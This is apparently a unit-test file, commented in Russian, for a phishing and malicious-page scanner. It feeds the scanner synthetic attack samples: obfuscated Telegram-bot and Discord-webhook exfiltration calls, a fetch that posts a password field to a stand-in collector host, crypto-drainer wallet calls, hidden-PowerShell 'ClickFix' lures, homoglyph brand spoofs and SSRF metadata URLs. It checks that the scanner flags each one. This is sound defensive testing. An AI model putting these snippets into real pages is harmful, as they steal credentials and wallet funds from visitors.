from __future__ import annotations

import asyncio
import atexit
import os
import shutil
import sqlite3
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

# В модульных тестах отключаем фоновые сетевые запросы и изолируем DATA_DIR во временной папке
# (чтобы прогон тестов никогда не создавал секреты/БД внутри каталога проекта)
os.environ["URL_CHECKER_DISABLE_AUTO_FEEDS"] = "1"
_TEST_DATA_DIR = tempfile.mkdtemp(prefix="urlchecker-unittest-")
os.environ["URL_CHECKER_DATA_DIR"] = _TEST_DATA_DIR
atexit.register(lambda: shutil.rmtree(_TEST_DATA_DIR, ignore_errors=True))

from backend.analyzers.dom_analyzer import analyze_dom
from backend.analyzers.js_analyzer import analyze_js
from backend.analyzers.scorer import compute_contextual_risk
from backend.analyzers.url_analyzer import (
    analyze_url,
    get_public_suffix,
    get_registrable_domain,
    is_trusted_hostname,
)
from backend.analyzers.web3_analyzer import analyze_web3
from backend.fetcher import FetchResult, SSRFBlockedError, validate_and_resolve_url
from backend.main import (
    API_TOKEN,
    execute_scan,
    is_allowed_host,
    is_allowed_origin,
    storage,
    verify_api_request_security,
)
from backend.models import DomStats, NetworkInfo, ScanReport, ScanRequest
from backend.storage import ScanStorage, build_cache_key
from backend.unpacker import unpack_content


def _run_static_pipeline(url: str, html: str, scripts: list[str] | None = None):
    scripts_list = scripts or []
    unpack_res = unpack_content(url, html, scripts_list)
    url_res = analyze_url(url, url, [url])
    dom_res = analyze_dom(
        url,
        html,
        unpack_res.unpacked_fragments,
        scripts_list,
        url_res.is_trusted_domain,
    )
    js_res = analyze_js(
        html,
        scripts_list,
        unpack_res.unpacked_fragments,
        url_res.is_trusted_domain,
    )
    web3_res = analyze_web3(
        html,
        scripts_list,
        unpack_res.unpacked_fragments,
        url_res.is_trusted_domain,
    )
    score, verdict, summary, findings = compute_contextual_risk(
        url_res=url_res,
        dom_res=dom_res,
        js_res=js_res,
        web3_res=web3_res,
        unpack_res=unpack_res,
        html_was_inspected=bool(html.strip() or scripts_list or unpack_res.unpacked_fragments),
    )
    return score, verdict, summary, {f.id for f in findings}


class TestUrlCheckerEngine(unittest.TestCase):
    # =========================================================================
    # 1. Все 11 исходных приёмов обхода (включая расширенный тест atob)
    # =========================================================================
    def test_all_11_original_evasion_scenarios(self) -> None:
        neutral_url = "https://neutral-portal-check.com/page"

        # 1) Токен Telegram разбит на части ("api.tele"+"gram.org")
        s1_score, s1_verdict, _, s1_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Welcome</p></body></html>",
            ['const u = "https://api.tele" + "gram.org/bot123456789:AAH_SecretToken123456789/sendMessage";'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", s1_ids)
        self.assertGreaterEqual(s1_score, 65)
        self.assertIn(s1_verdict, {"DANGEROUS", "CRITICAL"})

        # 2) window["ethereum"], "eth_"+"sign" (дрейнер)
        s2_score, s2_verdict, _, s2_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Claim</p></body></html>",
            ['window["ethereum"].request({ method: "eth_" + "sign" });'],
        )
        self.assertIn("WEB3_PERMIT_BLIND_SIGN", s2_ids)
        self.assertIn("COMPOUND_WEB3_DRAINER", s2_ids)
        self.assertEqual(s2_verdict, "CRITICAL")
        self.assertGreaterEqual(s2_score, 80)

        # 3) atob через window["at"+"ob"] — проверяем все 4 вариации (включая короткий base64 и алиас)
        for atob_script in (
            'document.write(window["at" + "ob"]("PGlucHV0IHR5cGU9cGFzc3dvcmQ+"));',
            'eval(window["at" + "ob"]("YWxlcnQoMSk="));',
            'const b = "PGlucHV0IHR5cGU9cGFzc3dvcmQ+"; document.write(window["at"+"ob"](b));',
            'const fn = window["at"+"ob"]; document.write(fn("PGlucHV0IHR5cGU9cGFzc3dvcmQ+"));',
        ):
            with self.subTest(atob_script=atob_script):
                s3_score, s3_verdict, _, s3_ids = _run_static_pipeline(
                    neutral_url,
                    "<html><body><p>Loading</p></body></html>",
                    [atob_script],
                )
                self.assertIn("UNPACK_HIDDEN_PAYLOAD", s3_ids)
                self.assertIn(s3_verdict, {"DANGEROUS", "CRITICAL"})
                self.assertGreaterEqual(s3_score, 65)

        # 4) Скрытый iframe через CSS-класс в <style>, а не inline style
        s4_score, s4_verdict, _, s4_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><style>.ghost-frame { display: none; }</style></head>
              <body>
                <p>Normal content text.</p>
                <iframe class="ghost-frame" src="https://external-loader.org/frame"></iframe>
              </body>
            </html>
            """,
        )
        self.assertIn("DOM_HIDDEN_IFRAME", s4_ids)
        self.assertGreaterEqual(s4_score, 35)
        self.assertEqual(s4_verdict, "SUSPICIOUS")

        # 5) Команда PowerShell в видимом тексте страницы с приманкой Win+R / Ctrl+V
        s5_score, s5_verdict, _, s5_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h2>Verify you are human</h2>
              <p>Press Win + R, then press Ctrl + V and hit Enter:</p>
              <code>powershell.exe -w hidden -EncodedCommand SUVYIChOZXctT2JqZWN0KQ==</code>
            </body></html>
            """,
        )
        self.assertIn("DOM_CLICKFIX_TEXT_LURE", s5_ids)
        self.assertEqual(s5_verdict, "CRITICAL")
        self.assertGreaterEqual(s5_score, 80)

        # 6) Страница из одной картинки с QR-кодом (Quishing)
        s6_score, s6_verdict, _, s6_ids = _run_static_pipeline(
            neutral_url,
            '<html><body><img src="/assets/login-qr-code.png" alt="Scan QR"></body></html>',
        )
        self.assertIn("DOM_QUISHING_OR_IMAGE_LURE", s6_ids)
        self.assertEqual(s6_verdict, "SUSPICIOUS")

        # 7) <meta http-equiv="refresh"> на фишинговый сайт
        s7_score, s7_verdict, _, s7_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><meta http-equiv="refresh" content="0; url=https://paypa1-login.top/verify"></head>
              <body><p>Redirecting...</p></body>
            </html>
            """,
        )
        self.assertIn("DOM_META_REFRESH_REDIRECT", s7_ids)
        self.assertIn("URL_BRAND_TYPOSQUATTING", s7_ids)
        self.assertEqual(s7_verdict, "CRITICAL")

        # 8) 12 полей <input> под seed-фразу БЕЗ слов «seed» и «mnemonic»
        inputs_12 = "".join(f'<input type="text" name="w{i}">' for i in range(1, 13))
        s8_score, s8_verdict, _, s8_ids = _run_static_pipeline(
            neutral_url,
            f"<html><body><p>Enter your 12 words below:</p><form>{inputs_12}</form></body></html>",
        )
        self.assertIn("DOM_SEED_PHRASE_HARVEST", s8_ids)
        self.assertIn(s8_verdict, {"DANGEROUS", "CRITICAL"})

        # 9) Форма пароля, данные уходят через fetch на чужой хост
        s9_score, s9_verdict, _, s9_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Sign in to portal</p><form><input type='password' id='p'></form></body></html>",
            ['fetch("https://foreign-collector.org/steal", { method: "POST", body: document.getElementById("p").value });'],
        )
        self.assertIn("DOM_JS_CREDENTIAL_EXFIL", s9_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", s9_ids)
        self.assertEqual(s9_verdict, "CRITICAL")
        self.assertGreaterEqual(s9_score, 85)

        # 10) Бренд «Sign in to your Google account» в <h1>, а не в <title>, плюс пароль
        s10_score, s10_verdict, _, s10_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><title>Auth Portal</title></head>
              <body>
                <h1>Sign in to your Google account</h1>
                <form><input type="password" name="pwd"></form>
              </body>
            </html>
            """,
        )
        self.assertIn("DOM_TITLE_BRAND_MISMATCH", s10_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", s10_ids)
        self.assertEqual(s10_verdict, "CRITICAL")
        self.assertGreaterEqual(s10_score, 90)

        # 11) Поле пароля создаётся скриптом ("pass"+"word")
        s11_score, s11_verdict, _, s11_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>Welcome to portal login</p><input id='f'></body></html>",
            ['const el = document.getElementById("f"); el.type = "pass" + "word";'],
        )
        self.assertIn("JS_DYNAMIC_PASSWORD_INPUT", s11_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", s11_ids)
        self.assertEqual(s11_verdict, "CRITICAL")
        self.assertGreaterEqual(s11_score, 90)

    # =========================================================================
    # 2. Все 6 НОВЫХ приёмов обхода (join("."), шаблонные строки, .reverse(), !0, гомоглифы, -webkit-text-security)
    # =========================================================================
    def test_all_6_new_evasion_techniques(self) -> None:
        neutral_url = "https://neutral-portal-check.com/page"

        # Новый обход 1: ["api","telegram","org"].join(".")
        n1_score, n1_verdict, _, n1_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>App</p></body></html>",
            ['const host = ["api", "telegram", "org"].join("."); fetch("https://" + host + "/bot123456789:AAH_SecretToken123456789/sendMessage");'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", n1_ids)
        self.assertGreaterEqual(n1_score, 65)
        self.assertIn(n1_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 2: Шаблонная строка `https://api.${d}.org/...`
        n2_score, n2_verdict, _, n2_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>App</p></body></html>",
            ['const d = "telegram"; fetch(`https://api.${d}.org/bot123456789:AAH_SecretToken123456789/sendMessage`);'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", n2_ids)
        self.assertGreaterEqual(n2_score, 65)
        self.assertIn(n2_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 3: Строка записана задом наперёд и развёрнута .reverse()
        reversed_tg = "https://api.telegram.org/bot123456789:AAH_SecretToken123456789/sendMessage"[::-1]
        n3_score, n3_verdict, _, n3_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>App</p></body></html>",
            [f'const u = "{reversed_tg}".split("").reverse().join(""); fetch(u);'],
        )
        self.assertIn("DOM_EXFIL_TELEGRAM_BOT", n3_ids)
        self.assertGreaterEqual(n3_score, 65)
        self.assertIn(n3_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 4: Дрейнер через contract.setApprovalForAll(spender, !0) (!0 вместо true)
        n4_score, n4_verdict, _, n4_ids = _run_static_pipeline(
            neutral_url,
            "<html><body><p>NFT Mint</p></body></html>",
            ["contract.setApprovalForAll(spender, !0);"],
        )
        self.assertIn("WEB3_DRAINER_APPROVAL", n4_ids)
        self.assertGreaterEqual(n4_score, 65)
        self.assertIn(n4_verdict, {"DANGEROUS", "CRITICAL"})

        # Новый обход 5: Бренд с гомоглифами (кириллические «і», «о») в <h1>
        # 'Gооgle' с кириллическими 'о' (\u043e) и 'Mіcrosoft' с кириллической 'і' (\u0456)
        n5_score, n5_verdict, _, n5_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h1>Sign in to G\u043e\u043egle</h1>
              <form><input type="password" name="p"></form>
            </body></html>
            """,
        )
        self.assertIn("DOM_HOMOGLYPH_BRAND_SPOOF", n5_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", n5_ids)
        self.assertEqual(n5_verdict, "CRITICAL")
        self.assertGreaterEqual(n5_score, 90)

        # Новый обход 6: Бренд в заголовке и поле пароля, замаскированное как type="text" с -webkit-text-security
        n6_score, n6_verdict, _, n6_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h1>Sign in to PayPal</h1>
              <form>
                <input type="text" name="user">
                <input type="text" name="pass" style="-webkit-text-security: disc;">
              </form>
            </body></html>
            """,
        )
        self.assertIn("DOM_DISGUISED_PASSWORD_INPUT", n6_ids)
        self.assertIn("DOM_TITLE_BRAND_MISMATCH", n6_ids)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", n6_ids)
        self.assertEqual(n6_verdict, "CRITICAL")
        self.assertEqual(n6_score, 100)

    # =========================================================================
    # 3. Устранение всех 5 классов ложных срабатываний на легитимных страницах
    # =========================================================================
    def test_all_5_reported_false_positive_scenarios_are_safe(self) -> None:
        neutral_url = "https://independent-site-example.org/page"

        # FP 1: Блог с командой powershell -Command "winget install node" в <code> (без приманки Win+R)
        fp1_score, fp1_verdict, _, fp1_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h1>How to install Node.js on Windows</h1>
              <p>Open a terminal and run the following command:</p>
              <pre><code>powershell -Command "winget install OpenJS.NodeJS.LTS"</code></pre>
            </body></html>
            """,
        )
        self.assertEqual(fp1_verdict, "SAFE")
        self.assertEqual(fp1_score, 0)
        self.assertEqual(len(fp1_ids), 0)

        # FP 2: Нормальная форма входа магазина на своём домене
        fp2_score, fp2_verdict, _, _ = _run_static_pipeline(
            "https://cozy-local-bookstore.com/account/login",
            """
            <html>
              <head><title>Cozy Local Bookstore — Sign In</title></head>
              <body>
                <h1>Customer Login</h1>
                <form action="/account/login" method="POST">
                  <input type="email" name="email">
                  <input type="password" name="password">
                  <button type="submit">Log In</button>
                </form>
              </body>
            </html>
            """,
        )
        self.assertEqual(fp2_verdict, "SAFE")
        self.assertLess(fp2_score, 20)

        # FP 3: Минифицированная библиотека с массивом _0x... без ротатора и эксплойтов
        fp3_score, fp3_verdict, _, _ = _run_static_pipeline(
            neutral_url,
            "<html><body><h1>Charts Library Demo</h1><p>Interactive chart below.</p></body></html>",
            ["var _0x1a2b = ['width', 'height', 'canvas', 'context']; console.log(_0x1a2b[0]);"],
        )
        self.assertEqual(fp3_verdict, "SAFE")
        self.assertLess(fp3_score, 20)

        # FP 4: Новостная страница с несколькими картинками и парой слов
        fp4_score, fp4_verdict, _, fp4_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h2>Photo of the Day</h2>
              <img src="/photos/sunset1.jpg" alt="Sunset">
              <img src="/photos/sunset2.jpg" alt="Mountains">
              <p>Taken in the Alps.</p>
            </body></html>
            """,
        )
        self.assertEqual(fp4_verdict, "SAFE")
        self.assertEqual(fp4_score, 0)
        self.assertEqual(len(fp4_ids), 0)

        # FP 5: Статья, где просто упомянут Google в <h1> и <title> (без формы входа)
        fp5_score, fp5_verdict, _, fp5_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><title>Why Google Changed Its Search Ranking Algorithm</title></head>
              <body>
                <h1>Inside Google Search Updates in 2026</h1>
                <p>Yesterday Google announced a major update to core ranking systems.</p>
              </body>
            </html>
            """,
        )
        self.assertEqual(fp5_verdict, "SAFE")
        self.assertEqual(fp5_score, 0)
        self.assertEqual(len(fp5_ids), 0)

    # =========================================================================
    # 4. Калибровочный регрессионный корпус: 25 легитимных + 25 вредоносных образцов
    # =========================================================================
    def test_calibration_corpus_25_legit_and_25_malicious(self) -> None:
        legitimate_corpus = [
            ("https://python.org/", "<html><head><title>Welcome to Python.org</title></head><body><h1>Python</h1><p>Programming language.</p></body></html>", []),
            ("https://github.com/login", "<html><head><title>Sign in to GitHub</title></head><body><form action='/session'><input type='password'></form></body></html>", []),
            ("https://accounts.google.com/", "<html><head><title>Sign in - Google Accounts</title></head><body><form><input type='password'></form></body></html>", []),
            ("https://my-bakery-shop.de/login", "<html><head><title>Bakery Login</title></head><body><form action='/login'><input type='password'></form></body></html>", []),
            ("https://indie-game-forum.net/signin", "<html><head><title>Indie Forum</title></head><body><form><input type='text'><input type='password'></form></body></html>", []),
            ("https://tech-blog.io/posts/apple-m4-review", "<html><head><title>Apple M4 Review</title></head><body><h1>Apple MacBook Review</h1><p>Great battery life.</p></body></html>", []),
            ("https://devops-weekly.org/powershell-tips", "<html><body><h1>PowerShell Tips</h1><code>powershell -Command 'Get-Process'</code></body></html>", []),
            ("https://linux-guide.net/curl-tutorial", "<html><body><h1>cURL Guide</h1><pre>curl -I https://example.com</pre></body></html>", []),
            ("https://photo-portfolio.art/gallery", "<html><body><h1>Gallery</h1><img src='1.jpg'><img src='2.jpg'><p>Portraits 2026</p></body></html>", []),
            ("https://crypto-news-daily.org/binance-news", "<html><head><title>Binance Market Update</title></head><body><h1>Bitcoin & Binance Volume</h1><p>Trading volume rose 5%.</p></body></html>", []),
            ("https://react-components.dev/docs", "<html><body><h1>Modal Component</h1><p>Documentation for modal dialogs.</p></body></html>", ["const e=document.createElement('div');e.className='modal';"]),
            ("https://math-tools.edu/calc", "<html><body><h1>Calculator</h1><input type='number'><input type='number'></body></html>", ["function add(a,b){return a+b;}"]),
            ("https://weather-station.ch/today", "<html><body><h1>Zurich Weather</h1><p>18°C Sunny</p></body></html>", ["fetch('/api/weather').then(r=>r.json());"]),
            ("https://travel-journal.es/madrid", "<html><body><h1>Madrid</h1><img src='plaza.jpg'><p>Sunny afternoon.</p></body></html>", []),
            ("https://open-source-lib.org/bundle", "<html><body><h1>Library</h1><p>v1.2.0</p></body></html>", ["var _0x99=['init','render','destroy','update'];"]),
            ("https://recipe-book.it/pasta", "<html><body><h1>Carbonara</h1><p>Eggs, pecorino, guanciale, pepper.</p></body></html>", []),
            ("https://local-dentist-clinic.ca/book", "<html><body><h1>Book Appointment</h1><form action='/book'><input type='text' name='name'><input type='tel' name='phone'></form></body></html>", []),
            ("https://chess-club-berlin.de/rankings", "<html><body><h1>Club Rankings</h1><table><tr><td>1. Magnus</td></tr></table></body></html>", []),
            ("https://music-festival.nl/lineup", "<html><body><h1>Lineup 2026</h1><p>Main stage schedule.</p></body></html>", []),
            ("https://history-museum.uk/exhibits", "<html><body><h1>Ancient Rome</h1><p>Open daily 9am-6pm.</p></body></html>", []),
            ("https://css-tricks-clone.dev/flexbox", "<html><head><style>.box { display: flex; }</style></head><body><h1>Flexbox Guide</h1><p>Layout tutorial.</p></body></html>", []),
            ("https://markdown-notes.app/readme", "<html><body><h1>Microsoft VS Code Extensions</h1><p>Top 10 extensions for productivity.</p></body></html>", []),
            ("https://boardgames-review.se/top10", "<html><body><h1>Top 10 Strategy Games</h1><p>Our annual ranking.</p></body></html>", []),
            ("https://running-marathon.fi/results", "<html><body><h1>Helsinki Marathon</h1><p>Official race results.</p></body></html>", []),
            ("https://coffee-roasters.co.nz/shop", "<html><body><h1>Single Origin Espresso</h1><p>Roasted fresh daily.</p></body></html>", []),
        ]

        for url, html, scripts in legitimate_corpus:
            with self.subTest(legit_url=url):
                score, verdict, _, f_ids = _run_static_pipeline(url, html, scripts)
                self.assertEqual(
                    verdict,
                    "SAFE",
                    f"Ложное срабатывание на легитимной странице {url}: {verdict} (score={score}, findings={f_ids})",
                )

        malicious_corpus = [
            # 1-5: Credential phishing & Brand spoofing
            ("https://paypa1-secure.top/login", "<html><head><title>PayPal Sign In</title></head><body><form><input type='password'></form></body></html>", []),
            ("https://g00gle-verify.xyz/auth", "<html><body><h1>Sign in to Google</h1><form><input type='password'></form></body></html>", []),
            ("https://sber-online-check.icu/", "<html><head><title>Sberbank Online</title></head><body><form><input type='password'></form></body></html>", []),
            ("https://gosuslugi-kabinet.click/", "<html><body><h1>Вход в Госуслуги</h1><form><input type='password'></form></body></html>", []),
            ("https://steam-trade-offer.monster/", "<html><head><title>Steam Community</title></head><body><form><input type='password'></form></body></html>", []),
            # 6-10: Telegram / Discord / Cross-origin Exfiltration
            ("https://auth-portal.org/", "<html><body><form><input type='password'></form></body></html>", ['fetch("https://api.telegram.org/bot99887766:AAH_SecretToken123456789/sendMessage");']),
            ("https://auth-portal2.org/", "<html><body><form><input type='password'></form></body></html>", ['const h=["api","telegram","org"].join(".");fetch("https://"+h+"/bot99887766:AAH_SecretToken123456789/sendMessage");']),
            ("https://auth-portal3.org/", "<html><body><form><input type='password'></form></body></html>", ['fetch("https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz1234567890");']),
            ("https://auth-portal4.org/", "<html><body><form action='http://198.51.100.55/grab.php'><input type='password'></form></body></html>", []),
            ("https://auth-portal5.org/", "<html><body><form action='mailto:hacker@evil.org'><input type='password'></form></body></html>", []),
            # 11-15: Web3 Crypto Drainers & Seed Phrase Harvesting
            ("https://uniswap-airdrop-claim.xyz/", "<html><body><h1>Claim UNI</h1></body></html>", ["window.ethereum.request({method:'eth_sign'});"]),
            ("https://nft-free-mint.top/", "<html><body><h1>Mint</h1></body></html>", ["contract.setApprovalForAll(attacker, !0);"]),
            ("https://permit-drain.org/", "<html><body><h1>Claim</h1></body></html>", ["window['ethereum'].request({method:'signTypedData_v4', params:[addr, 'PermitSingle']});"]),
            ("https://metamask-restore.io/", "<html><body><textarea placeholder='Enter 12 words seed phrase'></textarea></body></html>", []),
            ("https://wallet-recover.org/", "<html><body><form>" + "".join(f"<input name='w{i}'>" for i in range(12)) + "</form></body></html>", []),
            # 16-20: ClickFix, Drive-by Download, BitB, SVG XSS
            ("https://cloudflare-check.org/", "<html><body><p>Press Win + R then Ctrl + V: powershell.exe -w hidden -enc SUVYIA==</p></body></html>", []),
            ("https://captcha-verify.org/", "<html><body><p>Verify</p></body></html>", ["navigator.clipboard.writeText('powershell.exe -w hidden -EncodedCommand SUVYIA==');"]),
            ("https://browser-update.org/", "<html><body><p>Update</p></body></html>", ["const a=document.createElement('a');a.href='patch.exe';a.download='patch.exe';"]),
            ("https://oauth-popup.org/", "<html><body><div>https://accounts.google.com/v3/signin</div><form><input type='password'></form></body></html>", []),
            ("https://svg-payload.org/", "<html><body><svg onload='alert(1)'><script>fetch('https://evil.com')</script></svg></body></html>", []),
            # 21-25: Homoglyphs, Disguised Password, Reverse String, Data URI, Punycode
            ("https://homoglyph-test.org/", "<html><body><h1>Sign in to M\u0456crosoft</h1><form><input type='password'></form></body></html>", []),
            ("https://css-mask-test.org/", "<html><body><h1>Sign in to Apple</h1><input type='text' style='-webkit-text-security: disc'></body></html>", []),
            ("https://reverse-test.org/", "<html><body><p>App</p></body></html>", ['const u="egasseMdnes/987654321nekoTterceS_HAA:987654321tob/gro.margelet.ipa//:sptth".split("").reverse().join("");fetch(u);']),
            ("data:text/html;base64,PGZvcm0+PGlucHV0IHR5cGU9cGFzc3dvcmQ+PC9mb3JtPg==", "", []),
            ("https://google.com@evil-phish.xyz/login", "<html><body><form><input type='password'></form></body></html>", []),
        ]

        for url, html, scripts in malicious_corpus:
            with self.subTest(malicious_url=url):
                score, verdict, _, f_ids = _run_static_pipeline(url, html, scripts)
                self.assertIn(
                    verdict,
                    {"DANGEROUS", "CRITICAL"},
                    f"Пропуск вредоносного образца {url}: получен {verdict} (score={score}, findings={f_ids})",
                )

    # =========================================================================
    # 5. Быстрый тест сетевой ошибки (UNKNOWN) без ожидания DNS-таймаута
    # =========================================================================
    def test_network_error_returns_unknown_verdict_and_young_domain_boost(self) -> None:
        fake_failed_fetch = FetchResult(
            final_url="https://unreachable-domain.example/about",
            error="Не удалось разрешить DNS для 'unreachable-domain.example'",
        )
        with patch("backend.main.safe_fetch_page", return_value=fake_failed_fetch):
            rep_unreachable = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://unreachable-domain.example/about",
                        force_rescan=True,
                    )
                )
            )
            self.assertEqual(rep_unreachable.verdict, "UNKNOWN")

        rep_young = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="http://127.0.0.1:8000/demo/safe-page",
                    rendered_html="<html><body><p>Portal login</p><form><input type='password'></form></body></html>",
                    simulated_domain_age_days=3,
                    force_rescan=True,
                )
            )
        )
        self.assertEqual(rep_young.verdict, "CRITICAL")
        self.assertIn("REP_NEWLY_REGISTERED_DOMAIN", {f.id for f in rep_young.findings})
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", {f.id for f in rep_young.findings})

    # =========================================================================
    # 6. Тесты хостингов пользовательского контента и PSL
    # =========================================================================
    def test_user_content_hosts_and_public_suffix_list(self) -> None:
        for host in (
            "evil.github.io",
            "github.io",
            "raw.githubusercontent.com",
            "storage.googleapis.com",
            "docs.google.com",
            "sites.google.com",
            "evil.google.com",
        ):
            self.assertFalse(is_trusted_hostname(host))

        self.assertEqual(get_public_suffix("evil.co.uk"), "co.uk")
        self.assertEqual(get_registrable_domain("evil.co.uk"), "evil.co.uk")
        self.assertEqual(get_registrable_domain("phish-paypal.com.br"), "phish-paypal.com.br")
        self.assertEqual(get_registrable_domain("attacker.github.io"), "attacker.github.io")

    # =========================================================================
    # 7. Тесты SSRF-защиты и живого 302 редиректа во внутреннюю сеть
    # =========================================================================
    def test_ssrf_blocks_all_internal_and_obfuscated_ips_and_redirects(self) -> None:
        for bad_url in (
            "http://127.0.0.1/admin",
            "http://169.254.169.254/latest/meta-data/",
            "http://0x7f.1/",
            "http://2130706433/",
            "http://0177.0.0.1/",
            "http://[::1]/",
            "http://[::ffff:127.0.0.1]/",
        ):
            with self.assertRaises(SSRFBlockedError):
                validate_and_resolve_url(bad_url)

        rep = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="http://127.0.0.1:8000/demo/ssrf-redirect",
                    force_rescan=True,
                )
            )
        )
        self.assertEqual(rep.verdict, "CRITICAL")
        self.assertIn("NET_SSRF_REDIRECT_BLOCKED", {f.id for f in rep.findings})
        self.assertTrue(
            any("[BLOCKED SSRF] http://169.254.169.254" in hop for hop in rep.network.redirect_chain)
        )

    # =========================================================================
    # 8. Прямая проверка SQLite: rendered_html и значения инпутов НЕ сохраняются
    # =========================================================================
    def test_rendered_html_never_stored_in_sqlite(self) -> None:
        secret_input_val = "SUPER_SECRET_PASSWORD_VALUE_998877"
        unique_dom_marker = "UNIQUE_RENDERED_DOM_BODY_MARKER_112233"
        rendered_html = f"""
        <html>
          <body>
            <p>{unique_dom_marker}</p>
            <form action="http://198.51.100.99/steal">
              <input type="password" name="pw" value="{secret_input_val}">
            </form>
          </body>
        </html>
        """
        rep = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="http://127.0.0.1:8000/demo/safe-page",
                    rendered_html=rendered_html,
                    force_rescan=True,
                )
            )
        )
        self.assertEqual(rep.dom_stats.password_inputs, 1)

        conn = sqlite3.connect(str(storage.db_path))
        try:
            rows = conn.execute(
                "SELECT scan_id, target_url, normalized_url, final_url, report_json FROM scans WHERE scan_id = ?",
                (rep.scan_id,),
            ).fetchall()
            self.assertEqual(len(rows), 1)
            for col_val in rows[0]:
                col_str = str(col_val)
                self.assertNotIn(secret_input_val, col_str)
                self.assertNotIn(unique_dom_marker, col_str)
        finally:
            conn.close()

    # =========================================================================
    # 9. Тесты кэша по хэшу DOM и ротации истории SQLite
    # =========================================================================
    def test_storage_rotation_and_dom_hash_cache(self) -> None:
        key1 = build_cache_key("https://example.com", "<html><body>v1</body></html>")
        key2 = build_cache_key("https://example.com", "<html><body>v2</body></html>")
        self.assertNotEqual(key1, key2)
        self.assertTrue(key1.startswith("https://example.com/#cfg:"))
        self.assertIn("|dom:", key1)

        with tempfile.TemporaryDirectory() as tmpdir:
            db_file = Path(tmpdir) / "test_history.db"
            with ScanStorage(db_path=db_file, max_rows=5) as store:
                for i in range(10):
                    rep = ScanReport(
                        scan_id=f"id-{i}",
                        target_url=f"https://example.com/{i}",
                        final_url=f"https://example.com/{i}",
                        timestamp="2026-11-18T00:00:00Z",
                        risk_score=10,
                        verdict="SAFE",
                        summary="OK",
                        network=NetworkInfo(status_code=200),
                        findings=[],
                        dom_stats=DomStats(),
                    )
                    store.save_report(f"https://example.com/{i}", rep)

                history = store.list_history(limit=20)
                self.assertEqual(len(history), 5)
                self.assertEqual(history[0].scan_id, "id-9")

    # =========================================================================
    # 10. Тест безопасности локального API (bootstrap закрыт по умолчанию)
    # =========================================================================
    def test_api_security_origin_host_and_bootstrap_disabled_by_default(self) -> None:
        self.assertFalse(is_allowed_origin("null"))
        self.assertFalse(is_allowed_origin("https://evil-attacker.com"))
        self.assertFalse(is_allowed_host("evil-rebind.com:8000"))

        ok_boot, code_boot, _ = verify_api_request_security(
            path="/api/v1/auth-bootstrap",
            method="GET",
            host_header="127.0.0.1:8000",
            origin_header="http://127.0.0.1:8000",
            sec_fetch_site="same-origin",
            client_header="web-dashboard",
            token_header=None,
        )
        self.assertFalse(ok_boot)
        self.assertEqual(code_boot, 403)

        ok_scan, code_scan, _ = verify_api_request_security(
            path="/api/v1/scan",
            method="POST",
            host_header="127.0.0.1:8000",
            origin_header="http://127.0.0.1:8000",
            sec_fetch_site="same-origin",
            client_header="web-dashboard",
            token_header=API_TOKEN,
        )
        self.assertTrue(ok_scan)
        self.assertEqual(code_scan, 200)

    # =========================================================================
    # 11. Тесты защиты от DoS в нормализаторе, SSRF в RDAP и ротации аудит-лога
    # =========================================================================
    def test_security_hardening_dos_rdap_and_log_rotation(self) -> None:
        import time
        from backend.metrics import ScannerMetrics
        from backend.reputation import _RDAP_CACHE, _RDAP_MAX_ENTRIES, _SafeSSRFRedirectHandler, _rdap_cache_put
        from backend.unpacker import normalize_and_fold_js

        # 1) Алгоритмический DoS-тест: 3000 объявлений переменных должны обрабатываться < 0.5 сек (O(N))
        huge_vars_js = "\n".join(f'var v_{i} = "val_{i}";' for i in range(3000)) + "\nconst x = v_1 + v_2;"
        t0 = time.perf_counter()
        normalized, _ = normalize_and_fold_js(huge_vars_js)
        elapsed = time.perf_counter() - t0
        self.assertLess(elapsed, 0.5, f"Нормализация заняла слишком много времени ({elapsed:.2f}s) — риск DoS!")
        self.assertIn("val_1", normalized)

        # 2) RDAP SSRF-редирект блокируется
        handler = _SafeSSRFRedirectHandler()
        with self.assertRaises(SSRFBlockedError):
            handler.redirect_request(None, None, 302, "Found", {}, "http://127.0.0.1:8000/api/v1/history")

        # 3) LRU-кэш RDAP ограничен _RDAP_MAX_ENTRIES
        for idx in range(_RDAP_MAX_ENTRIES + 50):
            _rdap_cache_put(f"domain-{idx}.example", time.time(), 100)
        self.assertLessEqual(len(_RDAP_CACHE), _RDAP_MAX_ENTRIES)

        # 4) Ротация файла аудит-лога по размеру
        with tempfile.TemporaryDirectory() as tmpdir:
            log_file = Path(tmpdir) / "audit.log"
            m = ScannerMetrics(log_path=log_file, max_log_bytes=200)
            rep = ScanReport(
                scan_id="rot-1",
                target_url="https://example.com",
                final_url="https://example.com",
                timestamp="2026-11-19T00:00:00Z",
